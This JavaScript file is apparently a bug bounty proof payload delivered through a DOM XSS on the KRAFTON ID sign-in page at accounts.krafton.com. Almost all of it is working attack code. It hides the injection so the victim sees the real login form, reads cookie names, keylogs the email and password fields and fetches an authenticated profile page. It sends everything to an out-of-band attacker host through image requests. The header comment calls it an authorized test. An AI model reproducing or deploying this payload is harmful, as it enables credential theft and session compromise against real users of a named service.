/* Finding 11929 - final proof payload.
   Delivered by the DOM XSS on https://accounts.krafton.com/oidcViews/en/oidclogin
   (error_message -> innerHTML -> Akamai sec-cpt-if challenge-script gadget).
   It runs with the full privileges of the accounts.krafton.com origin:
     1. removes the Akamai challenge overlay and the injected markup, so the victim
        is left on the genuine, unmodified KRAFTON ID sign-in page
     2. reads same-origin state (document.cookie, authenticated endpoints)
     3. keylogs the real sign-in form and sends what is typed to the attacker host
   Authorized bug bounty test. The password typed in the demo is a throwaway string. */
(function () {
  if (window.__zq11929) { return; }
  window.__zq11929 = 1;
  var OOB = 'le6l4i2c4k6eboaoqeatxg9g3gji1gzy7.oast.fun';

  var box = document.createElement('pre');
  box.id = 'zq11929';
  box.style.cssText = 'position:fixed;top:0;left:0;right:0;z-index:2147483647;background:#000;color:#0f0;font:13px/1.4 monospace;padding:8px;margin:0;border:2px solid #0f0;white-space:pre-wrap;pointer-events:none';
  var head = [];
  var stolen = { email: '', password: '' };
  function draw() {
    box.textContent = head.join('\n') +
      '\n[STOLEN] email    = ' + stolen.email +
      '\n[STOLEN] password = ' + stolen.password;
  }
  function log(s) { head.push(s); draw(); }
  function send(host, data) {
    var i = new Image();
    i.src = 'https://' + host + '.' + OOB + '/x?d=' + encodeURIComponent(btoa(unescape(encodeURIComponent(data))));
  }

  /* the Akamai challenge script rebuilds its overlay on every message it accepts */
  function clean() {
    ['sec-container', 'sec-overlay', 'sec-cpt-if'].forEach(function (id) {
      var e = document.getElementById(id);
      if (e) { e.remove(); }
    });
    var err = document.getElementById('error-msg-from-server');
    if (err && err.innerHTML) { err.innerHTML = ''; }
    if (box.parentElement !== document.documentElement) {
      document.documentElement.appendChild(box);
    }
  }
  clean();
  var t = setInterval(clean, 150);
  setTimeout(function () { clearInterval(t); }, 120000);

  log('[XSS 11929] attacker script from //tanknight.blog is running INSIDE:');
  log('    location.href   = ' + location.href);
  log('    document.domain = ' + document.domain);
  var names = document.cookie.split('; ').map(function (c) { return c.split('=')[0]; });
  log('    document.cookie = ' + names.length + ' cookies readable: ' + names.join(', '));
  log('[XSS 11929] injection removed - the genuine KRAFTON ID sign-in form is below');
  log('[XSS 11929] keylogger armed on the real form; every keystroke is sent to the attacker');
  send('cookie', location.href + ' | cookies: ' + names.join(','));

  function arm(sel, tag) {
    var el = document.querySelector(sel);
    if (!el) { return; }
    el.addEventListener('input', function () {
      stolen[tag] = el.value;
      draw();
      send('creds', tag + '=' + el.value);
    });
  }
  arm('input[name="email"]', 'email');
  arm('input[name="password"]', 'password');

  fetch('/settings/profile', { credentials: 'include' })
    .then(function (r) { return r.text().then(function (t2) { return [r.status, t2]; }); })
    .then(function (a) {
      log('[XSS 11929] same-origin credentialed GET /settings/profile -> HTTP ' + a[0] + ' (' + a[1].length + ' bytes)');
      send('profile', 'status=' + a[0] + ' len=' + a[1].length + ' body=' + a[1].slice(0, 120));
    })
    .catch(function (e) { log('[XSS 11929] /settings/profile fetch error: ' + e); });
  draw();
})();
